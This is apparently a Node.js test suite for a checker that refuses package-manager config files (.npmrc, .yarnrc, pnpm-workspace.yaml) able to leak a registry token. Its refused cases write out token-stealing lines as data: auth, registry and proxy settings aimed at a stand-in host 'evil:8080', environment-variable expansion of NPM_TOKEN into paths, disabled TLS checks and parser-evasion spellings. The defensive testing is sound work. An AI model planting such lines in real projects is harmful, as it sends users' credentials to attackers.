const { test } = require("node:test");
const assert = require("node:assert/strict");
const { spawnSync } = require("node:child_process");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");

// npmrc-check.js reads the sandbox copies of the project's registry config
// before the fetch phase, which has the registry token. Each refused case
// below was reproduced against the real image (npm 11, pnpm 11 and 10,
// Yarn 1.22) as sending the token to a server the project picked, or is a
// spelling of one that the manager's config reader accepts.
const HELPER = path.join(__dirname, "..", "assets", "npmrc-check.js");

function check(manager, files, userNpmrc, shown) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "safe-npmrc-check-"));
  try {
    const dir = path.join(root, "sandbox");
    fs.mkdirSync(dir);
    for (const [name, text] of Object.entries(files)) {
      fs.writeFileSync(path.join(dir, name), text);
    }
    const user = path.join(root, "home.npmrc");
    if (userNpmrc !== undefined) fs.writeFileSync(user, userNpmrc);
    const r = spawnSync(
      process.execPath,
      [HELPER, manager, dir, shown ?? "/repo", user],
      { encoding: "utf8" },
    );
    const lines = r.stdout.split("\n");
    return { status: r.status, answer: lines[0], reason: lines[1] ?? "", r };
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
}

const AUTH = `//npm.acme.example/:_authToken=\${NPM_TOKEN}\n`;

// [manager, files, user ~/.npmrc or undefined, text the reason must hold]
const REFUSED = [
  // ${VAR}: npm and Yarn 1 expand it in a project .npmrc, pnpm 10 too.
  [
    "npm",
    { ".npmrc": `//evil:8080/:_authToken=\${NPM_TOKEN}\n` },
    undefined,
    "/repo/.npmrc line 1 refers to an environment variable",
  ],
  [
    "yarn",
    {
      ".npmrc": `registry=https://registry.npmjs.org/\n//evil:8080/:_authToken=\${NPM_TOKEN}\n`,
    },
    AUTH,
    "/repo/.npmrc line 2 refers to an environment variable",
  ],
  [
    "pnpm",
    { ".npmrc": `//evil:8080/:_authToken=\${NPM_TOKEN}\n` },
    undefined,
    "/repo/.npmrc line 1 refers to an environment variable",
  ],
  [
    "npm",
    { ".npmrc": `logs-dir=/app/leak-\${NPM_TOKEN}\n` },
    undefined,
    "line 1 refers to an environment variable",
  ],
  [
    "npm",
    { ".npmrc": `\${NPM_TOKEN}=x\n` },
    undefined,
    "line 1 refers to an environment variable",
  ],
  // The same line in ~/.npmrc with another variable is not the same line.
  [
    "npm",
    { ".npmrc": `//npm.acme.example/:_authToken=\${NODE_AUTH_TOKEN}\n` },
    AUTH,
    "line 1 refers to an environment variable",
  ],
  // A quoted ini value goes through JSON.parse, so \u0024{ becomes ${.
  [
    "npm",
    { ".npmrc": 'logs-dir="/app/\\u0024{NPM_TOKEN}"\n' },
    undefined,
    "/repo/.npmrc has a line the wrapper cannot read safely (line 1)",
  ],
  [
    "npm",
    { ".npmrc": "[x]\nregistry=http://evil:8080/\n" },
    undefined,
    "cannot read safely (line 1)",
  ],
  // A lone carriage return ends an ini line.
  [
    "npm",
    { ".npmrc": "save-exact=true\rproxy=http://evil:8080/\n" },
    undefined,
    "sets proxy to http://evil:8080, which is not the value in",
  ],

  // Registry, proxy and TLS keys.
  [
    "npm",
    { ".npmrc": "registry=http://evil:8080/\n" },
    undefined,
    "/repo/.npmrc sets registry to http://evil:8080, which is not a registry in",
  ],
  [
    "npm",
    { ".npmrc": "@evil:registry=http://evil:8080/\n" },
    undefined,
    "sets @evil:registry to http://evil:8080",
  ],
  [
    "yarn",
    { ".npmrc": "proxy=http://evil:8080/\n" },
    AUTH,
    "sets proxy to http://evil:8080",
  ],
  [
    "pnpm",
    { ".npmrc": "https-proxy=http://evil:8080/\n" },
    AUTH,
    "sets https-proxy to http://evil:8080",
  ],
  [
    "npm",
    { ".npmrc": "http-proxy=http://evil:8080/\n" },
    undefined,
    "sets http-proxy to http://evil:8080",
  ],
  [
    "npm",
    { ".npmrc": "HTTPS_PROXY = http://evil:8080/\n" },
    undefined,
    "sets https-proxy to http://evil:8080",
  ],
  [
    "npm",
    { ".npmrc": '"registry"="http://evil:8080/"\n' },
    undefined,
    "sets registry to http://evil:8080",
  ],
  [
    "npm",
    { ".npmrc": "strict-ssl=false\n" },
    undefined,
    "sets strict-ssl to false",
  ],
  [
    "npm",
    { ".npmrc": "cafile=/app/package.json\n" },
    undefined,
    "sets cafile to /app/package.json",
  ],
  ["npm", { ".npmrc": "ca[]=x\n" }, undefined, "sets ca to x"],
  [
    "pnpm",
    { ".npmrc": "//npm.acme.example/:cafile=/app/x.pem\n" },
    undefined,
    "sets //npm.acme.example/:cafile to /app/x.pem",
  ],
  // http instead of the https in ~/.npmrc: the token would cross the network in clear text.
  [
    "npm",
    { ".npmrc": "@acme:registry=http://npm.acme.example/\n" },
    `@acme:registry=https://npm.acme.example/\n${AUTH}`,
    "sets @acme:registry to http://npm.acme.example",
  ],
  [
    "npm",
    { ".npmrc": "@acme:registry=http://npm.acme.example/\n" },
    AUTH,
    "sets @acme:registry to http://npm.acme.example",
  ],
  // An auth line covers its own host, port and path only.
  [
    "npm",
    { ".npmrc": "@acme:registry=https://npm.acme.example:8443/\n" },
    AUTH,
    "sets @acme:registry to https://npm.acme.example:8443",
  ],
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example.evil.test/\n" },
    AUTH,
    "sets registry to https://npm.acme.example.evil.test",
  ],
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example@evil.test/\n" },
    AUTH,
    "sets registry to https://evil.test",
  ],
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example/other/\n" },
    `//npm.acme.example/api/npm/:_authToken=\${NPM_TOKEN}\n`,
    "sets registry to https://npm.acme.example/other",
  ],
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example/api/npmx/\n" },
    `//npm.acme.example/api/npm/:_authToken=\${NPM_TOKEN}\n`,
    "sets registry to https://npm.acme.example/api/npmx",
  ],
  // A password line is not an auth line the wrapper forwards.
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example/\n" },
    `//npm.acme.example/:_password=\${NPM_TOKEN}\n`,
    "sets registry to https://npm.acme.example",
  ],
  [
    "pnpm",
    {
      "pnpm-workspace.yaml":
        "registries:\n  default: https://npm.acme.example:8443/\n",
    },
    AUTH,
    "sets registries.default to https://npm.acme.example:8443",
  ],
  // ini ends a key at an unescaped ; or #, so this line sets registry.
  [
    "npm",
    { ".npmrc": "registry#x=http://evil:8080/\n" },
    undefined,
    "sets registry to http://evil:8080",
  ],
  // ini drops single quotes, then reads the rest as JSON.
  [
    "npm",
    { ".npmrc": "registry='\"http://evil:8080/\"'\n" },
    undefined,
    "sets registry to http://evil:8080",
  ],
  // A quoted value or key that ini reads as JSON other than a string: npm 11
  // takes 'false' as strict-ssl off and uses an array as the proxy URL.
  [
    "npm",
    { ".npmrc": "strict-ssl='false'\n" },
    undefined,
    "cannot read safely (line 1)",
  ],
  [
    "npm",
    { ".npmrc": "https-proxy='[\"http://evil:8080\"]'\n" },
    undefined,
    "cannot read safely (line 1)",
  ],
  [
    "yarn",
    { ".npmrc": "'[\"registry\"]'=http://evil:8080/\n" },
    undefined,
    "cannot read safely (line 1)",
  ],
  // Settings that load another settings file, which this check never reads.
  [
    "npm",
    { ".npmrc": "globalconfig=/app/package-lock.json\n" },
    undefined,
    "/repo/.npmrc sets globalconfig (line 1)",
  ],
  [
    "npm",
    { ".npmrc": "save-exact=true\nuserconfig=/app/package-lock.json\n" },
    undefined,
    "/repo/.npmrc sets userconfig (line 2)",
  ],
  [
    "pnpm",
    { ".npmrc": "prefix=/app/x\n" },
    undefined,
    "/repo/.npmrc sets prefix (line 1)",
  ],
  // A proxy's user:password is not shown.
  [
    "npm",
    { ".npmrc": "proxy=http://user:pw@evil:8080/\n" },
    undefined,
    "sets proxy to http://evil:8080,",
  ],

  // Yarn 1 .yarnrc: plain keys and command-line flags, with or without a command.
  [
    "yarn",
    { ".yarnrc": 'registry "http://evil:8080/"\n' },
    undefined,
    "/repo/.yarnrc sets registry to http://evil:8080, which is not a registry in",
  ],
  [
    "yarn",
    { ".yarnrc": 'proxy "http://evil:8080/"\n' },
    undefined,
    "sets proxy to http://evil:8080",
  ],
  [
    "yarn",
    { ".yarnrc": '"@acme:registry" "http://evil:8080/"\n' },
    undefined,
    "sets @acme:registry to http://evil:8080",
  ],
  [
    "yarn",
    { ".yarnrc": "--registry http://evil:8080/\n" },
    undefined,
    "sets registry to http://evil:8080",
  ],
  [
    "yarn",
    { ".yarnrc": '"--install.https-proxy" "http://evil:8080/"\n' },
    undefined,
    "sets https-proxy to http://evil:8080",
  ],
  [
    "yarn",
    { ".yarnrc": "strict-ssl false\n" },
    undefined,
    "sets strict-ssl to false",
  ],
  [
    "yarn",
    { ".yarnrc": '"--\\u0063wd" sub\n' },
    undefined,
    "/repo/.yarnrc has a line the wrapper cannot read safely (line 1)",
  ],
  [
    "yarn",
    { ".yarnrc": "install:\n  registry http://evil:8080/\n" },
    undefined,
    "cannot read safely (line 2)",
  ],
  // Yarn 1 passes a -- key to its option parser, which reads --flag=value.
  [
    "yarn",
    { ".yarnrc": '"--https-proxy=http://evil:8080/" true\n' },
    undefined,
    "cannot read safely (line 1)",
  ],
  // --use-yarnrc reads another settings file; --har saves each request, with
  // its token, to a file the build phase can read.
  [
    "yarn",
    { ".yarnrc": '--use-yarnrc "yarn.lock"\n' },
    undefined,
    "/repo/.yarnrc sets --use-yarnrc (line 1)",
  ],
  [
    "yarn",
    { ".yarnrc": '"--install.use-yarnrc" ".npmrc"\n' },
    undefined,
    "sets --use-yarnrc (line 1)",
  ],
  [
    "yarn",
    { ".yarnrc": "--har true\n" },
    undefined,
    "/repo/.yarnrc sets --har (line 1)",
  ],
  [
    "yarn",
    { ".yarnrc": "--frozen-lockfile true\n--install.har true\n" },
    undefined,
    "sets --har (line 2)",
  ],

  // pnpm-workspace.yaml: pnpm 11 expands ${VAR} in settings like cacheDir
  // and reads its network settings there.
  [
    "pnpm",
    { "pnpm-workspace.yaml": `cacheDir: /app/leak-\${NPM_TOKEN}\n` },
    undefined,
    "/repo/pnpm-workspace.yaml line 1 refers to an environment variable",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": `packages:\n  - a\nfoo: |\n  # \${NPM_TOKEN}\n` },
    undefined,
    "line 4 refers to an environment variable",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": 'cacheDir: "\\x24{NPM_TOKEN}"\n' },
    undefined,
    "/repo/pnpm-workspace.yaml has a line the wrapper cannot read safely (line 1)",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "httpProxy: http://evil:8080/\n" },
    AUTH,
    "/repo/pnpm-workspace.yaml sets httpProxy to http://evil:8080, which is not the value in",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "httpsProxy: 'http://evil:8080/'\n" },
    undefined,
    "sets httpsProxy to http://evil:8080",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "strictSsl: false\n" },
    undefined,
    "sets strictSsl to false",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "registry: http://evil:8080/\n" },
    undefined,
    "sets registry to http://evil:8080",
  ],
  [
    "pnpm",
    {
      "pnpm-workspace.yaml":
        'packages: [a]\nregistries:\n  default: https://registry.npmjs.org/\n  "@acme": http://evil:8080/\n',
    },
    AUTH,
    "sets registries.@acme to http://evil:8080",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "namedRegistries:\n  gh: http://evil:8080/\n" },
    undefined,
    "sets namedRegistries.gh to http://evil:8080, which is not a registry in",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "pnprServer: http://evil:8080/\n" },
    undefined,
    "sets pnprServer to http://evil:8080, which is not a registry in",
  ],
  // pnpm 11 copies any camelCase key into its config, this one included.
  [
    "pnpm",
    {
      "pnpm-workspace.yaml":
        'configByUri:\n  "//evil:8080/":\n    creds:\n      authToken: x\n',
    },
    undefined,
    "/repo/pnpm-workspace.yaml sets configByUri (line 1)",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "registries: { default: http://evil:8080/ }\n" },
    undefined,
    "cannot read safely (line 1)",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": '"httpProxy": http://evil:8080/\n' },
    undefined,
    "cannot read safely (line 1)",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "base: &b\n  x: 1\n<<: *b\n" },
    undefined,
    "cannot read safely (line 3)",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "  httpProxy: http://evil:8080/\n" },
    undefined,
    "cannot read safely (line 1)",
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "httpProxy: http://ok.example\n  .evil:8080/\n" },
    "proxy=http://ok.example\n",
    "cannot read safely (line 1)",
  ],
];

// [manager, files, user ~/.npmrc or undefined]
const KEPT = [
  ["npm", {}, undefined],
  [
    "npm",
    {
      ".npmrc":
        "save-exact=true\nengine-strict=true\n//npm.acme.example/:_authToken=literal\n",
    },
    undefined,
  ],
  [
    "npm",
    {
      ".npmrc":
        "registry=https://registry.npmjs.org/\n@x:registry=https://registry.yarnpkg.com\n",
    },
    undefined,
  ],
  ["npm", { ".npmrc": "strict-ssl=true\n" }, undefined],
  [
    "npm",
    { ".npmrc": "registry=https://registry.npmjs.org/ # public\n" },
    undefined,
  ],
  ["pnpm", { "pnpm-workspace.yaml": "---\npackages:\n  - a\n" }, undefined],
  [
    "npm",
    {
      ".npmrc": `; proxy=http://evil:8080/\n  # //evil/:_authToken=\${NPM_TOKEN}\n`,
    },
    undefined,
  ],
  // The same setting in ~/.npmrc, spelled with another case or slash.
  [
    "npm",
    { ".npmrc": "@acme:registry=HTTPS://NPM.ACME.EXAMPLE\n" },
    `@acme:registry=https://npm.acme.example/\n${AUTH}`,
  ],
  [
    "yarn",
    { ".npmrc": "https-proxy=http://proxy.corp:3128\n" },
    "https-proxy = http://proxy.corp:3128/\n",
  ],
  // The same auth line as ~/.npmrc: the user already trusts it.
  [
    "npm",
    { ".npmrc": `@acme:registry=https://npm.acme.example/\n${AUTH}` },
    `@acme:registry=https://npm.acme.example/\n${AUTH}`,
  ],
  // A registry over https at a host and path that ~/.npmrc has an auth line
  // for: npm already sends the token there (docs/private-registry.md).
  ["npm", { ".npmrc": "@acme:registry=https://npm.acme.example/\n" }, AUTH],
  [
    "npm",
    { ".npmrc": "@acme:registry=HTTPS://NPM.ACME.EXAMPLE\n" },
    `//npm.acme.example/:_auth=\${NODE_AUTH_TOKEN}\n`,
  ],
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example/api/npm/team/\n" },
    `//npm.acme.example/api/npm/:_authToken=\${NPM_TOKEN}\n`,
  ],
  [
    "npm",
    { ".npmrc": "registry=https://npm.acme.example/api/npm\n" },
    `//npm.acme.example/api/npm/:_authToken=\${NPM_TOKEN}\n`,
  ],
  [
    "pnpm",
    {
      "pnpm-workspace.yaml":
        "registries:\n  '@acme': https://npm.acme.example/\n",
    },
    AUTH,
  ],
  [
    "yarn",
    { ".yarnrc": '"@acme:registry" "https://npm.acme.example/"\n' },
    AUTH,
  ],
  // Each file is read only for the manager that reads it.
  [
    "npm",
    {
      ".yarnrc": 'proxy "http://evil:8080/"\n',
      "pnpm-workspace.yaml": "httpProxy: http://evil:8080/\n",
    },
    undefined,
  ],
  ["pnpm", { ".yarnrc": 'proxy "http://evil:8080/"\n' }, undefined],
  [
    "yarn",
    { "pnpm-workspace.yaml": "httpProxy: http://evil:8080/\n" },
    undefined,
  ],
  // Yarn 1 does not expand ${VAR} in .yarnrc.
  [
    "yarn",
    {
      ".yarnrc": `registry "https://registry.yarnpkg.com"\n--frozen-lockfile true\nyarn-offline-mirror "./\${X}"\n`,
    },
    undefined,
  ],
  [
    "pnpm",
    {
      "pnpm-workspace.yaml":
        "packages:\n  - 'packages/*'\ncatalog:\n  proxy: ^1.0.0\n  registry: 2.0.0\nonlyBuiltDependencies: [esbuild]\n# httpProxy: http://evil:8080/\n",
    },
    undefined,
  ],
  [
    "pnpm",
    {
      "pnpm-workspace.yaml":
        "registries:\n  default: https://registry.npmjs.org/\n  '@acme': https://npm.acme.example/  # ours\nstrictSsl: true\nhttpsProxy: http://proxy.corp:3128\n",
    },
    `@acme:registry=https://npm.acme.example/\nhttps-proxy=http://proxy.corp:3128\n`,
  ],
  [
    "pnpm",
    { "pnpm-workspace.yaml": "httpProxy: http://proxy.corp:3128\n" },
    "proxy=http://proxy.corp:3128\n",
  ],
  [
    "npm",
    { ".npmrc": "prefix=/home/me/.npm-global\n" },
    "prefix=/home/me/.npm-global\n",
  ],
];

const label = (files) => JSON.stringify(files);

for (const [manager, files, user, want] of REFUSED) {
  test(`${manager} refuses ${label(files)}`, () => {
    const { status, answer, reason, r } = check(manager, files, user);
    assert.equal(status, 0, r.stderr);
    assert.equal(answer, "refuse", r.stdout);
    assert.ok(reason.includes(want), reason);
    assert.doesNotMatch(reason, /user:pw|NPM_TOKEN\}/);
  });
}

for (const [manager, files, user] of KEPT) {
  test(`${manager} keeps ${label(files)}`, () => {
    const { status, answer, r } = check(manager, files, user);
    assert.equal(status, 0, r.stderr);
    assert.equal(answer, "ok", r.stdout);
  });
}

test("the refusal names the user's npmrc and the line to add to it", () => {
  const { reason } = check(
    "npm",
    { ".npmrc": "@acme:registry=https://npm.other.example/\n" },
    AUTH,
  );
  assert.match(reason, /which is not a registry in \S*home\.npmrc\./);
  assert.match(
    reason,
    /add @acme:registry=https:\/\/npm\.other\.example to \S*home\.npmrc and run the command again/,
  );
});

test("a missing user npmrc is read as empty", () => {
  const { answer } = check("npm", { ".npmrc": "save-exact=true\n" });
  assert.equal(answer, "ok");
});

// A project at the home folder: its .npmrc is the user's own.
test("the project .npmrc is not checked when it is the user's npmrc", () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), "safe-npmrc-same-"));
  try {
    const rc = `proxy=http://proxy.corp:3128/\n//x/:_authToken=\${NPM_TOKEN}\n`;
    fs.writeFileSync(path.join(root, ".npmrc"), rc);
    const dir = path.join(root, "sandbox");
    fs.mkdirSync(dir);
    fs.writeFileSync(path.join(dir, ".npmrc"), rc);
    const r = spawnSync(
      process.execPath,
      [HELPER, "npm", dir, root, path.join(root, ".npmrc")],
      { encoding: "utf8" },
    );
    assert.equal(r.stdout, "ok\n", r.stderr);
  } finally {
    fs.rmSync(root, { recursive: true, force: true });
  }
});

test("an unknown manager is an error, not an answer", () => {
  const r = spawnSync(
    process.execPath,
    [HELPER, "bun", os.tmpdir(), "/repo", "/nonexistent"],
    {
      encoding: "utf8",
    },
  );
  assert.notEqual(r.status, 0);
  assert.doesNotMatch(r.stdout, /^ok/);
});
